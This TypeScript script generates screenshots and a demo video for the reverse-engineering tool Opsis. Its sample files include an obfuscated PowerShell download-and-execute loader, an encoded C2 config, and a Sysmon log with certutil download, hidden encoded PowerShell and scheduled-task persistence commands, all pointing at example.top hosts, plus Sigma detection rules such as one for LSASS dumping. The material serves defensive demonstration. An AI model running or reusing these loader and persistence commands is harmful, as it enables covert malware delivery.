// Screenshots, animation and presentation video of Opsis, on real free software.
// Drives the real web interface in headless Edge or Chrome (DevTools protocol) and runs the real commands.
// The video is a real usage session recorded frame by frame: moving cursor, clicks, keyboard
// typing, scrolling, tools run from the interface, then a terminal where the commands are typed.
// No local path appears: a fake home folder is given to the interface and every path is erased
// from the screen before each frame.
//   node scripts/media.ts --apk termux.apk --rust rollup.node --go esbuild [--image debian.tar] [--ovmf OVMF_VARS_4M.ms.fd] [--pkg munkitools.pkg] [--autoit WhyNotWin11.exe] [--bun opencode.exe] [--only 11-cli-mcp,social-preview] [--out docs/media] [--no-stills] [--no-video]
// --ovmf: UEFI variable store (Debian ovmf package, BSD); --pkg: signed macOS installer package (Munki, Apache-2.0).
// --autoit: compiled AutoIt application (WhyNotWin11, LGPL-3.0); --bun: Bun --compile executable (opencode, MIT).
// --image: container image (docker save) for a system inventory; the vulnerability search then queries
// OSV.dev, CISA and FIRST (names, versions and CVE identifiers only).
import { spawn, execFileSync, spawnSync } from 'node:child_process';
import { mkdirSync, mkdtempSync, writeFileSync, readFileSync, existsSync, copyFileSync, rmSync } from 'node:fs';
import { createServer } from 'node:http';
import { createServer as tcpServer } from 'node:net';
import { createSocket } from 'node:dgram';
import { connect as tlsConnect } from 'node:tls';
import { tmpdir, homedir } from 'node:os';
import { join, basename, resolve } from 'node:path';
import { deflateSync, deflateRawSync } from 'node:zlib';
import { fileURLToPath } from 'node:url';
const ROOT = resolve(fileURLToPath(new URL('..', import.meta.url)));
const { cdpTargets, Cdp } = await import(new URL('../src/external/cdp.ts', import.meta.url).href);
const { openArchive } = await import(new URL('../src/archive/archive.ts', import.meta.url).href);
const { loadProgram } = await import(new URL('../src/native/program.ts', import.meta.url).href);
const { readPng } = await import(new URL('../src/formats/image.ts', import.meta.url).href);
const { defragment } = await import(new URL('./mp4.ts', import.meta.url).href);
const { browsers, socialPreview } = await import(new URL('./social.ts', import.meta.url).href);

const arg = (k: string, d = '') => { const i = process.argv.indexOf('--' + k); return i > 0 ? process.argv[i + 1] : d; };
const flag = (k: string) => process.argv.includes('--' + k);
// --only <names, separated by commas>: takes again these pictures only (the animation and the film are left out)
const only = arg('only') ? new Set(arg('only').split(',')) : null, wanted = (name: string) => !only || only.has(name);
const APK = resolve(arg('apk')), RUST = resolve(arg('rust')), GO = resolve(arg('go')), OUT = resolve(arg('out', join(ROOT, 'docs', 'media'))), IMAGE = arg('image') ? resolve(arg('image')) : '', OVMF = arg('ovmf') ? resolve(arg('ovmf')) : '', PKG = arg('pkg') ? resolve(arg('pkg')) : '', AU3 = arg('autoit') ? resolve(arg('autoit')) : '', BUN = arg('bun') ? resolve(arg('bun')) : '';
for (const f of [APK, RUST, GO, ...(IMAGE ? [IMAGE] : []), ...(OVMF ? [OVMF] : []), ...(PKG ? [PKG] : [])]) if (!existsSync(f)) { console.error('Missing file:', f); process.exit(2); }
// Tool counts read from the registry (never written by hand)
const { createRegistry } = await import(new URL('../src/app.ts', import.meta.url).href);
const TOOLS = createRegistry().list() as { core?: boolean }[], NT = TOOLS.length, NC = TOOLS.filter((t) => t.core).length;
const { languages } = await import(new URL('../src/engines/sleigh/languages.ts', import.meta.url).href), CPUS = languages().size;
mkdirSync(OUT, { recursive: true });
const TMP = mkdtempSync(join(tmpdir(), 'opsis-media-')), HOME = join(TMP, 'home'), WORK = join(TMP, 'demo'), W = 1600, H = 900, VW = 1920, VH = 1080;
mkdirSync(WORK, { recursive: true });
const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));
// Every local path disappears from the images: only the file names remain
const SECRET = [TMP, WORK, ROOT, homedir(), tmpdir(), resolve(APK, '..'), resolve(RUST, '..'), resolve(GO, '..'), ...[IMAGE, OVMF, PKG].filter(Boolean).map((p) => resolve(p, '..'))].flatMap((p) => [p, p.replace(/\\/g, '/')]).sort((a, b) => b.length - a.length);
const clean = (s: string) => { for (const p of SECRET) s = s.split(p).join('…'); return s.replace(/…[\\/]/g, '').replace(/[A-Za-z]:[\\/]Users[\\/][^\\/\s]+/g, '~'); };

// Samples: copied under short names into the demonstration folder
const apkData = readFileSync(APK), ar = openArchive(apkData, 'zip', basename(APK))!;
const ent = (p: string) => ar.entries.find((e: any) => e.path === p)!.read();
const LIB = join(WORK, 'libtermux.so'), RAW = join(WORK, 'dump.bin');
copyFileSync(APK, join(WORK, 'termux.apk')); copyFileSync(RUST, join(WORK, 'rollup.node')); copyFileSync(GO, join(WORK, 'esbuild'));
if (IMAGE) copyFileSync(IMAGE, join(WORK, 'debian-12.1.tar'));
if (OVMF) copyFileSync(OVMF, join(WORK, 'OVMF_VARS.ms.fd'));
if (PKG) copyFileSync(PKG, join(WORK, 'munkitools.pkg'));
if (AU3) copyFileSync(AU3, join(WORK, 'WhyNotWin11.exe'));
if (BUN) copyFileSync(BUN, join(WORK, 'opencode.exe'));
writeFileSync(LIB, ent('lib/x86/libtermux.so'));
{ const p = loadProgram(ent('lib/armeabi-v7a/libtermux.so'), {}); writeFileSync(RAW, Buffer.from(p.segs.find((s: any) => s.name === '.text').data)); }
// Obfuscated demonstration PowerShell script (harmless: example addresses only)
{
  const inner = "$u = 'http://stage2.example.top/update.ps1'\n(New-Object Net.WebClient).DownloadString($u) | Out-File \"$env:TEMP\\update.ps1\"\nStart-Process powershell -ArgumentList '-WindowStyle Hidden -File update.ps1'";
  const l2 = `IEX (New-Object IO.StreamReader(New-Object IO.Compression.DeflateStream([IO.MemoryStream][Convert]::FromBase64String('${deflateRawSync(Buffer.from(inner)).toString('base64')}'),[IO.Compression.CompressionMode]::Decompress))).ReadToEnd()`;
  writeFileSync(join(WORK, 'loader.ps1'), ["$a = 'pow' + 'ers' + 'hell'", "$b = ('{2}{0}{1}' -f 'xec','ution','-E')", "$c = [char]0x42 + [char]121 + 'pa' + 'ss'", `& $a $b $c -nop -w hidden -enc ${Buffer.from(l2, 'utf16le').toString('base64')}`, ".($env:ComSpec[4,15,25]-join'') 'Write-Host done'"].join('\n'));
  writeFileSync(join(WORK, 'blob.txt'), Buffer.from(deflateSync(Buffer.from('config: c2=https://cdn.example.top/api  key=7f3a9c  interval=600')).map((x) => x ^ 0x5a)).toString('base64'));
}
// Sysmon log (wevtutil XML export) and demonstration Sigma rules, written here: harmless content (example
// domains), rules written for Opsis (MIT), including a correlation rule to show what is not supported.
{
  const ev = (rec: number, time: string, d: Record<string, string>) => `<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="Microsoft-Windows-Sysmon" Guid="{5770385f-c22a-43e0-bf4c-06f5698ffbd9}"/><EventID>1</EventID><Version>5</Version><Level>4</Level><Task>1</Task><Opcode>0</Opcode><Keywords>0x8000000000000000</Keywords><TimeCreated SystemTime="${time}"/><EventRecordID>${rec}</EventRecordID><Correlation/><Execution ProcessID="2964" ThreadID="3868"/><Channel>Microsoft-Windows-Sysmon/Operational</Channel><Computer>WKS-042.corp.example</Computer><Security UserID="S-1-5-18"/></System><EventData>${Object.entries(d).map(([k, v]) => `<Data Name="${k}">${v.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/"/g, '&quot;')}</Data>`).join('')}</EventData></Event>`;
  const p = (image: string, cmd: string, parent: string) => ({ Image: image, CommandLine: cmd, ParentImage: parent, User: 'CORP\\alice', IntegrityLevel: 'Medium' });
  const enc = Buffer.from("IEX (New-Object Net.WebClient).DownloadString('http://stage2.example.top/update.ps1')", 'utf16le').toString('base64');
  writeFileSync(join(WORK, 'sysmon.xml'), `<Events>\n${[
    ev(1001, '2026-11-30T08:59:58.120Z', p('C:\\Windows\\System32\\notepad.exe', 'notepad.exe C:\\Users\\alice\\notes.txt', 'C:\\Windows\\explorer.exe')),
    ev(1002, '2026-11-30T09:00:03.481Z', p('C:\\Windows\\System32\\whoami.exe', 'whoami /all', 'C:\\Windows\\System32\\cmd.exe')),
    ev(1003, '2026-11-30T09:00:09.902Z', p('C:\\Windows\\System32\\certutil.exe', 'certutil -urlcache -split -f http://stage2.example.top/tool.txt C:\\Users\\Public\\tool.txt', 'C:\\Windows\\System32\\cmd.exe')),
    ev(1004, '2026-11-30T09:00:15.337Z', p('C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', `powershell.exe -nop -w hidden \u2013enc ${enc}`, 'C:\\Windows\\System32\\cmd.exe')),
    ev(1005, '2026-11-30T09:00:21.764Z', p('C:\\Windows\\System32\\schtasks.exe', 'schtasks /create /tn "Updater" /tr "powershell -w hidden -f C:\\Users\\Public\\update.ps1" /sc onlogon', 'C:\\Windows\\System32\\cmd.exe')),
    ev(1006, '2026-11-30T09:01:02.015Z', p('C:\\Program Files\\Mozilla Firefox\\firefox.exe', '"C:\\Program Files\\Mozilla Firefox\\firefox.exe"', 'C:\\Windows\\explorer.exe')),
  ].join('\n')}\n</Events>\n`);
  mkdirSync(join(WORK, 'rules'), { recursive: true });
  const rule = (file: string, title: string, id: string, level: string, tags: string[], detection: string) => writeFileSync(join(WORK, 'rules', file), `title: ${title}\nid: ${id}\nstatus: experimental\ndescription: Demonstration rule written for Opsis.\nauthor: Opsis\nlogsource:\n    category: process_creation\n    product: windows\ndetection:\n${detection}\nlevel: ${level}\ntags:\n${tags.map((t) => `    - ${t}`).join('\n')}\n`);
  rule('whoami_discovery.yml', 'Account discovery with whoami', 'b2a6d8f0-1c3e-4f5a-9b7c-0d1e2f3a4b5c', 'medium', ['attack.discovery', 'attack.t1033'], "    selection:\n        Image|endswith: '\\whoami.exe'\n    condition: selection");
  rule('certutil_download.yml', 'Certutil downloads a file', 'c3b7e9a1-2d4f-4a6b-8c9d-1e2f3a4b5c6d', 'high', ['attack.command-and-control', 'attack.t1105'], "    selection:\n        Image|endswith: '\\certutil.exe'\n        CommandLine|contains|all:\n            - 'urlcache'\n            - 'http'\n    condition: selection");
  rule('powershell_encoded.yml', 'Hidden PowerShell with an encoded command', 'd4c8fa02-3e5a-4b7c-9dae-2f3a4b5c6d7e', 'high', ['attack.execution', 'attack.t1059.001'], "    selection:\n        Image|endswith: '\\powershell.exe'\n        CommandLine|windash|contains: ' -enc '\n    hidden:\n        CommandLine|windash|contains: ' -w hidden'\n    condition: selection and hidden");
  rule('schtasks_logon.yml', 'Scheduled task started at every logon', 'e5d9ab13-4f6b-4c8d-aebf-3a4b5c6d7e8f', 'medium', ['attack.persistence', 'attack.t1053.005'], "    selection:\n        Image|endswith: '\\schtasks.exe'\n        CommandLine|contains|all:\n            - '/create'\n            - 'onlogon'\n    condition: selection");
  rule('lsass_minidump.yml', 'Credential dumping from LSASS memory', 'f6eabc24-5a7c-4d9e-bfc0-4b5c6d7e8f90', 'critical', ['attack.credential-access', 'attack.t1003.001'], "    selection:\n        CommandLine|contains|all:\n            - 'comsvcs'\n            - 'MiniDump'\n    condition: selection");
  writeFileSync(join(WORK, 'rules', 'many_failed_logons.yml'), 'title: Many failed logons from one source\nid: 0a1b2c3d-6b8d-4eaf-80d1-5c6d7e8f9a01\nstatus: experimental\ndescription: Demonstration correlation rule written for Opsis.\nauthor: Opsis\ncorrelation:\n    type: event_count\n    rules:\n        - failed_logon\n    group-by:\n        - IpAddress\n    timespan: 5m\n    condition:\n        gte: 10\nlevel: high\n');
}

// Interface: the real “opsis ui” command, with the demonstration folder as current and home folder
const port = 7300 + Math.floor(Math.random() * 600);
const ui = spawn(process.execPath, [join(ROOT, 'bin', 'opsis.mjs'), 'ui', '--no-open'], { cwd: WORK, env: { ...process.env, OPSIS_HOME: HOME, OPSIS_PORT: String(port), USERPROFILE: WORK, HOME: WORK }, stdio: ['ignore', 'ignore', 'pipe'] });
let url = '';
ui.stderr.on('data', (d) => { const m = String(d).match(/https?:\/\/127\.0\.0\.1:\d+\/#\S+/); if (m) url = m[0]; });
for (let i = 0; i < 80 && !url; i++) await sleep(250);
if (!url) throw new Error('interface not started');

// Local recorder of TLS handshakes: real clients (Edge over TCP and QUIC, curl, Node.js) connect
// to it; nothing answers, nothing leaves the machine. Their bytes become a capture (hellos.pcap).
const TCPP = 7900 + Math.floor(Math.random() * 500), UDPP = TCPP + 1, heard: { proto: 'tcp' | 'udp'; sport: number; dport: number; data: Buffer }[] = [];
// (the client port is read on connection: after closing, it is no longer known). Once the ClientHello
// is fully received, a TLS “handshake_failure” alert answers it: the client stops instead of retrying endlessly.
const ALERT = Buffer.from([0x15, 0x03, 0x03, 0x00, 0x02, 0x02, 0x28]);
const recorder = tcpServer((s) => {
  const parts: Buffer[] = [], sport = s.remotePort ?? 0;
  let answered = false;
  s.setTimeout(2000, () => s.destroy());
  s.on('data', (d) => { parts.push(d); const all = Buffer.concat(parts); if (!answered && all.length >= 5 && all[0] === 0x16 && all.length >= 5 + all.readUInt16BE(3)) { answered = true; s.end(ALERT); } });
  s.on('error', () => undefined);
  s.on('close', () => { const data = Buffer.concat(parts); if (data.length) heard.push({ proto: 'tcp', sport, dport: TCPP, data }); });
});
await new Promise<void>((r) => recorder.listen(TCPP, '127.0.0.1', () => r()));
const udp = createSocket('udp4');
udp.on('message', (m, info) => { if (heard.filter((h) => h.proto === 'udp').length < 12) heard.push({ proto: 'udp', sport: info.port, dport: UDPP, data: Buffer.from(m) }); });
await new Promise<void>((r) => udp.bind(UDPP, '127.0.0.1', () => r()));

// Headless browser (throwaway profile); the *.opsis.test names lead to the local recorder
const exe = browsers().find((b: string) => existsSync(b));
if (!exe) throw new Error('Edge or Chrome not found (BROWSER variable)');
const dport = 9400 + Math.floor(Math.random() * 400);
const br = spawn(exe, ['--headless=new', '--disable-gpu', '--no-first-run', '--no-default-browser-check', '--hide-scrollbars', `--user-data-dir=${join(TMP, 'browser')}`, `--remote-debugging-port=${dport}`, `--window-size=${VW},${VH}`, '--autoplay-policy=no-user-gesture-required', '--host-resolver-rules=MAP *.opsis.test 127.0.0.1', `--origin-to-force-quic-on=quic.opsis.test:${UDPP}`, 'about:blank'], { stdio: 'ignore' });
let page: any;
for (let i = 0; i < 60 && !page; i++) { await sleep(250); try { page = (await cdpTargets(dport)).find((x: any) => x.type === 'page'); } catch { /* startup */ } }
const c = await Cdp.open(page.ws);
await c.send('Page.enable'); await c.send('Runtime.enable');
// The security policy of the interface refuses injected styles: lifted for this throwaway browser only,
// long enough to display the cursor and the captions of the demonstration.
await c.send('Page.setBypassCSP', { enabled: true });
const viewport = (w: number, h: number) => c.send('Emulation.setDeviceMetricsOverride', { width: w, height: h, deviceScaleFactor: 1, mobile: false });
await viewport(W, H);
const ev = async (js: string, ms = 120_000) => { const r = await c.send('Runtime.evaluate', { expression: js, awaitPromise: true, returnByValue: true }, ms); if (r.exceptionDetails) throw new Error(r.exceptionDetails.exception?.description ?? r.exceptionDetails.text); return r.result.value; };
/** Runs a function in the page with these values as its arguments. */
const on = async (fn: string, ...args: unknown[]) => { const g = await c.send('Runtime.evaluate', { expression: 'globalThis', objectGroup: 'media' }), r = await c.send('Runtime.callFunctionOn', { functionDeclaration: fn, objectId: g.result.objectId, arguments: args.map((value) => ({ value })), awaitPromise: true, returnByValue: true }); if (r.exceptionDetails) throw new Error(r.exceptionDetails.exception?.description ?? r.exceptionDetails.text); return r.result.value; };
const idle = async (extra = 900) => { for (let ok = 0, i = 0; ok < 3 && i < 400; i++) { await sleep(250); ok = (await ev('window.opsis?.idle?.() ?? false')) ? ok + 1 : 0; } await sleep(extra); };

// ---------- Demonstration TLS capture: Edge (TCP, then QUIC), curl, Node.js → local recorder ----------
{
  const visit = async (u: string) => { await c.send('Page.navigate', { url: u }).catch(() => undefined); await sleep(3500); };
  await visit(`https://edge.opsis.test:${TCPP}/`);
  await visit(`https://quic.opsis.test:${UDPP}/`);
  const curl = ['C:/Windows/System32/curl.exe', '/usr/bin/curl'].find((f) => existsSync(f));
  // The recorder cuts after the ClientHello (TLS alert): no certificate is ever presented, validation
  // therefore stays active and the connections end in error, as expected
  if (curl) spawnSync(curl, ['-s', '--max-time', '3', '--resolve', `curl.opsis.test:${TCPP}:127.0.0.1`, `https://curl.opsis.test:${TCPP}/`], { stdio: 'ignore' });
  await new Promise<void>((r) => { const s = tlsConnect({ host: '127.0.0.1', port: TCPP, servername: 'node.opsis.test', ALPNProtocols: ['h2', 'http/1.1'] }); s.on('error', () => r()); s.on('close', () => r()); setTimeout(() => { s.destroy(); r(); }, 3000); });
  await sleep(2500);
  recorder.close(); udp.close();
  // pcap: Ethernet, IPv4 127.0.0.1 → 127.0.0.1, TCP (everything a client sent) or UDP (one datagram), around the received bytes
  const be16 = (v: number) => Buffer.from([v >> 8, v & 255]), be32 = (v: number) => { const b = Buffer.alloc(4); b.writeUInt32BE(v >>> 0); return b; }, le32 = (v: number) => { const b = Buffer.alloc(4); b.writeUInt32LE(v >>> 0); return b; }, lo = Buffer.from([127, 0, 0, 1]);
  const frame = (h: (typeof heard)[number]) => { const l4 = h.proto === 'tcp' ? Buffer.concat([be16(h.sport), be16(h.dport), be32(1), be32(0), Buffer.from([0x50, 0x18]), be16(65535), be16(0), be16(0), h.data]) : Buffer.concat([be16(h.sport), be16(h.dport), be16(8 + h.data.length), be16(0), h.data]); return Buffer.concat([Buffer.alloc(12), Buffer.from([8, 0, 0x45, 0]), be16(20 + l4.length), be16(0), be16(0), Buffer.from([64, h.proto === 'tcp' ? 6 : 17]), be16(0), lo, lo, l4]); };
  const t0 = Math.floor(Date.now() / 1000);
  writeFileSync(join(WORK, 'hellos.pcap'), Buffer.concat([le32(0xa1b2c3d4), Buffer.from([2, 0, 4, 0]), le32(0), le32(0), le32(65535), le32(1), ...heard.flatMap((h, i) => { const f = frame(h); return [le32(t0 + i), le32(0), le32(f.length), le32(f.length), f]; })]));
  console.log('TLS capture:', heard.map((h) => `${h.proto}:${h.data.length}`).join(' '));
}

// ---------- Helpers injected into each page: path eraser, cursor, captions, cards ----------
// Written in plain JavaScript: the function is injected as is from its source.
function pageHelpers(secrets: string[], demo: string[]) {
  const rep = (t: string) => { if (!t) return t; for (const p of secrets) if (t.includes(p)) t = t.split(p).join(demo.includes(p) ? '~\\demo' : '…'); return t.replace(/[A-Za-z]:[\\/]Users[\\/][^\\/\s"'<>]+/g, '~'); };
  const fix = (n: any) => {
    if (!n) return;
    if (n.nodeType === 3) { const v = rep(n.nodeValue); if (v !== n.nodeValue) n.nodeValue = v; return; }
    if (n.nodeType !== 1) return;
    if (n.removeAttribute) n.removeAttribute('title');
    const w = document.createTreeWalker(n, NodeFilter.SHOW_TEXT);
    for (let t = w.nextNode(); t; t = w.nextNode()) { const v = rep(t.nodeValue ?? ''); if (v !== t.nodeValue) t.nodeValue = v; }
    for (const e of n.querySelectorAll ? n.querySelectorAll('[title]') : []) e.removeAttribute('title');
  };
  const start = () => {
    new MutationObserver((ms) => { for (const m of ms) { if (m.type === 'characterData') fix(m.target); else if (m.type === 'attributes') fix(m.target); for (const x of m.addedNodes) fix(x); } }).observe(document.documentElement, { subtree: true, childList: true, characterData: true, attributes: true, attributeFilter: ['title'] });
    const tick = () => { for (const i of document.querySelectorAll('input,textarea')) { const v = rep((i as any).value); if (v !== (i as any).value) (i as any).value = v; } requestAnimationFrame(tick); };
    requestAnimationFrame(tick);
    fix(document.body);
    const css = document.createElement('style');
    css.textContent = '#__cur{position:fixed;left:0;top:0;width:30px;height:30px;z-index:2147483647;pointer-events:none;transform:translate(-100px,-100px);filter:drop-shadow(0 2px 3px #0009)}#__rip{position:fixed;z-index:2147483646;pointer-events:none;width:44px;height:44px;margin:-22px 0 0 -22px;border-radius:50%;border:3px solid #ffb86b;opacity:0;transform:scale(.3)}#__rip.go{animation:__r .45s ease-out}@keyframes __r{0%{opacity:.95;transform:scale(.3)}100%{opacity:0;transform:scale(1.4)}}#__cap{position:fixed;left:48px;bottom:44px;z-index:2147483645;pointer-events:none;max-width:1100px;padding:18px 26px;border-radius:14px;background:#0b1020e8;border:1px solid #ffffff22;box-shadow:0 18px 50px #0008;color:#fff;font:600 34px/1.25 "Segoe UI",system-ui,sans-serif;opacity:0;transform:translateY(16px);transition:opacity .45s,transform .45s}#__cap.on{opacity:1;transform:none}#__cap small{display:block;margin-top:6px;font:400 22px/1.3 "Segoe UI",system-ui,sans-serif;color:#b8c7ff}#__key{position:fixed;right:52px;bottom:52px;z-index:2147483645;pointer-events:none;padding:12px 20px;border-radius:12px;background:#1d2647f0;border:1px solid #ffffff30;color:#fff;font:600 30px "Segoe UI",system-ui,sans-serif;opacity:0;transition:opacity .2s}#__key.on{opacity:1}#__card{position:fixed;inset:0;z-index:2147483640;display:flex;flex-direction:column;align-items:center;justify-content:center;gap:18px;background:radial-gradient(1200px 700px at 30% 10%,#2a1430,transparent 60%),linear-gradient(135deg,#0b1020,#1b1446);color:#fff;font-family:"Segoe UI",system-ui,sans-serif;opacity:0;transition:opacity .7s;pointer-events:none}#__card.on{opacity:1}#__card b{font-size:130px;font-weight:800;letter-spacing:-2px}#__card span{font-size:44px;color:#b8c7ff}#__card code{font:500 34px Consolas,monospace;color:#7ee787}#__card img{width:150px;height:150px}';
    document.head.append(css);
    const cur = document.createElement('div'); cur.id = '__cur';
    cur.innerHTML = '<svg viewBox="0 0 24 24" width="30" height="30"><path d="M3 2 L3 20 L8 15.5 L11.5 22.5 L14.5 21 L11 14 L18 14 Z" fill="#fff" stroke="#111" stroke-width="1.4" stroke-linejoin="round"/></svg>';
    const rip = document.createElement('div'); rip.id = '__rip';
    const cap = document.createElement('div'); cap.id = '__cap';
    const key = document.createElement('div'); key.id = '__key';
    const card = document.createElement('div'); card.id = '__card';
    document.body.append(card, cap, key, rip, cur);
    let x = innerWidth / 2, y = innerHeight / 2;
    const place = () => { cur.style.transform = `translate(${x - 4}px,${y - 3}px)`; };
    place();
    const ease = (t: number) => (t < 0.5 ? 4 * t * t * t : 1 - Math.pow(-2 * t + 2, 3) / 2);
    (window as any).__h = {
      move: (tx: number, ty: number, ms: number) => new Promise((res) => {
        const x0 = x, y0 = y, dx = tx - x0, dy = ty - y0, len = Math.hypot(dx, dy) || 1, bend = Math.min(90, len * 0.18) * (Math.sin(x0 * 7.1 + y0 * 3.3) > 0 ? 1 : -1);
        const cx1 = x0 + dx * 0.3 - (dy / len) * bend, cy1 = y0 + dy * 0.3 + (dx / len) * bend, cx2 = x0 + dx * 0.75 - (dy / len) * bend * 0.4, cy2 = y0 + dy * 0.75 + (dx / len) * bend * 0.4, t0 = performance.now();
        const step = () => { const t = Math.min(1, (performance.now() - t0) / ms), e = ease(t), u = 1 - e; x = u * u * u * x0 + 3 * u * u * e * cx1 + 3 * u * e * e * cx2 + e * e * e * tx; y = u * u * u * y0 + 3 * u * u * e * cy1 + 3 * u * e * e * cy2 + e * e * e * ty; place(); if (t < 1) requestAnimationFrame(step); else res(true); };
        requestAnimationFrame(step);
      }),
      ripple: () => { rip.style.left = x + 'px'; rip.style.top = y + 'px'; rip.classList.remove('go'); void rip.offsetWidth; rip.classList.add('go'); return true; },
      caption: (t: string, s: string) => { if (!t) { cap.classList.remove('on'); return true; } cap.classList.remove('on'); setTimeout(() => { cap.innerHTML = ''; cap.append(t); if (s) { const sm = document.createElement('small'); sm.textContent = s; cap.append(sm); } cap.classList.add('on'); }, cap.textContent ? 300 : 0); return true; },
      keys: (k: string) => { key.textContent = k; key.classList.add('on'); setTimeout(() => key.classList.remove('on'), 1100); return true; },
      card: (logo: string, t: string, s: string, extra: string) => { card.innerHTML = ''; if (logo) { const i = document.createElement('img'); i.src = logo; card.append(i); } const b = document.createElement('b'); b.textContent = t; const sp = document.createElement('span'); sp.textContent = s; card.append(b, sp); if (extra) { const cd = document.createElement('code'); cd.textContent = extra; card.append(cd); } card.classList.add('on'); cur.style.opacity = '0'; cap.classList.remove('on'); return true; },
      uncard: () => { card.classList.remove('on'); cur.style.opacity = ''; return true; },
      at: () => [x, y],
      rect: (sel: string, text: string, nth: number) => {
        const all = [...document.querySelectorAll(sel)].filter((e: any) => { const r = e.getBoundingClientRect(); return r.width > 0 && r.height > 0 && (!text || (e.textContent ?? '').trim().toLowerCase().includes(text.toLowerCase())); });
        const e: any = all[nth ?? 0];
        if (!e) return null;
        e.scrollIntoView({ block: 'nearest' });
        const r = e.getBoundingClientRect();
        return [r.left + Math.min(r.width / 2, 60 + r.width * 0.2), r.top + r.height / 2, r.width, r.height];
      },
    };
  };
  if (document.readyState === 'loading') document.addEventListener('DOMContentLoaded', start); else start();
}
const DEMO = [WORK, WORK.replace(/\\/g, '/')];
await c.send('Page.addScriptToEvaluateOnNewDocument', { source: `(${pageHelpers.toString()})(${JSON.stringify(SECRET)}, ${JSON.stringify(DEMO)})` });

const shots: { name: string; png: Buffer; small: Buffer; caption: string; sub: string }[] = [];
const hideHelpers = () => ev(`(() => { for (const id of ['__cur', '__rip', '__cap', '__key']) { const e = document.getElementById(id); if (e) e.style.display = 'none'; } return true; })()`);
const showHelpers = () => ev(`(() => { for (const id of ['__cur', '__rip', '__cap', '__key']) { const e = document.getElementById(id); if (e) e.style.display = ''; } return true; })()`);
const shot = async (name: string, caption: string, sub: string) => {
  if (!wanted(name)) return;
  await hideHelpers(); await sleep(150);
  const big = Buffer.from((await c.send('Page.captureScreenshot', { format: 'png' })).data, 'base64');
  const small = Buffer.from((await c.send('Page.captureScreenshot', { format: 'png', clip: { x: 0, y: 0, width: W, height: H, scale: 0.75 } })).data, 'base64');
  writeFileSync(join(OUT, `${name}.png`), big); shots.push({ name, png: big, small, caption, sub }); console.log('capture', name);
  await showHelpers();
};
const run = (args: string[], env: Record<string, string> = {}) => clean(execFileSync(process.execPath, [join(ROOT, 'bin', 'opsis.mjs'), ...args], { cwd: WORK, env: { ...process.env, OPSIS_HOME: HOME, NO_COLOR: '1', ...env }, encoding: 'utf8', maxBuffer: 64 << 20 }).replace(/\x1b\[[0-9;]*m/g, ''));
const esc = (s: string) => s.replace(/&/g, '&amp;').replace(/</g, '&lt;');
const termHtml = (title: string) => `<!doctype html><meta charset="utf-8"><style>body{margin:0;background:radial-gradient(1000px 600px at 20% 0,#24123a,transparent 60%),#0b1020;font:16px/1.5 Consolas,'Cascadia Mono',monospace;color:#d6e2ff;display:flex;align-items:center;justify-content:center;height:100vh}.w{width:1380px;background:#121a33;border-radius:12px;box-shadow:0 30px 80px #0008;overflow:hidden;border:1px solid #26335c}.t{background:#1a2445;padding:10px 14px;display:flex;gap:8px;align-items:center;color:#8da2d8;font:13px system-ui}.d{width:12px;height:12px;border-radius:50%}pre{margin:0;padding:18px 22px;white-space:pre-wrap;overflow-wrap:anywhere;height:720px;overflow:hidden}.p{color:#7ee787}.c{color:#ffd580}.k{display:inline-block;width:9px;height:18px;background:#d6e2ff;vertical-align:-3px;animation:b 1s steps(1) infinite}@keyframes b{50%{opacity:0}}</style><div class="w"><div class="t"><span class="d" style="background:#ff5f57"></span><span class="d" style="background:#febc2e"></span><span class="d" style="background:#28c840"></span>&nbsp; ${esc(title)}</div><pre id="o"></pre></div>`;
const term = async (name: string, cmd: string, result: string | (() => string), caption: string, sub: string, max = 30) => {
  if (!wanted(name)) return;
  const out = typeof result === 'string' ? result : result();
  const lines = out.replace(/\nevidence ev_\w+.*$/m, '').trimEnd().split('\n'), body = lines.slice(0, max).join('\n') + (lines.length > max ? '\n…' : '');
  await c.send('Page.navigate', { url: 'data:text/html;base64,' + Buffer.from(termHtml('Terminal — opsis')).toString('base64') }); await sleep(700);
  await on("(h) => { document.getElementById('o').innerHTML = h; }", `<span class="p">$</span> <span class="c">${esc(cmd)}</span>\n${esc(body)}`);
  await sleep(200);
  await shot(name, caption, sub);
};
const clickRun = async () => { await ev(`(() => { const b = [...document.querySelectorAll('button.primary')].find((x) => x.textContent.trim() === 'Run'); b?.click(); return !!b; })()`); await idle(1500); };

// ---------- Still screenshots ----------
if (!flag('no-stills')) {
  if (['01-android', '02-pseudo-c', '03-graph', '04-strings', '12-yara-gen', '05-rust', '06-go', '07-tools', '13-deobfuscate', '14-iocs'].some(wanted)) {
    await c.send('Page.navigate', { url }); await sleep(2500);
    await ev(`(async () => { if (document.documentElement.dataset.theme !== 'dark') window.opsis.theme(); return true; })()`);
    await ev(`window.opsis.openPath('termux.apk')`); await idle(1500);
    await shot('01-android', 'Open anything: Android, iOS, Windows, Linux, macOS, firmware', 'Termux APK: manifest, permissions, components, signatures');
    const lib = await ev(`(async () => { const r = await window.opsis.call('unpack', { target: window.opsis.state.cur, action: 'open', path: 'lib/x86/libtermux.so' }); return r?.data?.id ?? r?.id ?? (r?.text?.match(/^id: (t\\d+)/m) ?? [])[1] ?? null; })()`);
    if (lib) { await ev(`window.opsis.openTarget(${JSON.stringify(lib)})`); await idle(); }
    await ev(`window.opsis.goAny('Java_com_termux_terminal_JNI_createSubprocess', 'c')`); await idle(2500);
    await shot('02-pseudo-c', 'Readable C: exact JNI types, real strings, named calls', `Ghidra decompiler embedded in WebAssembly, ${CPUS} processors`);
    await ev(`window.opsis.show('graph')`); await idle(1800);
    await shot('03-graph', 'Control-flow and call graphs', 'Every function, every path');
    await ev(`window.opsis.show('strings')`); await idle(1500);
    await shot('04-strings', 'Strings with the code that uses them', 'URLs, paths, keys, formats, classified');
    await ev(`window.opsis.toolsView('triage', 'yara_gen')`); await sleep(600); await clickRun();
    await shot('12-yara-gen', 'Generate a YARA rule in one click', 'Distinctive strings + wildcarded code, compiled and checked by YARA-X');
    await ev(`window.opsis.openPath('rollup.node')`); await idle(2500);
    const rf = await ev(`(async () => { const r = await window.opsis.call('rust_functions', { target: window.opsis.state.cur, origin: 'project', limit: 2000 }); const l = Array.isArray(r?.data) ? r.data : (r?.data?.functions ?? []); const ok = l.filter((x) => Number(x.size) >= 180 && Number(x.size) <= 700); ok.sort((a, b) => Number(b.size) - Number(a.size)); const row = ok[0] ?? l[0]; return row ? String(row.address) : null; })()`);
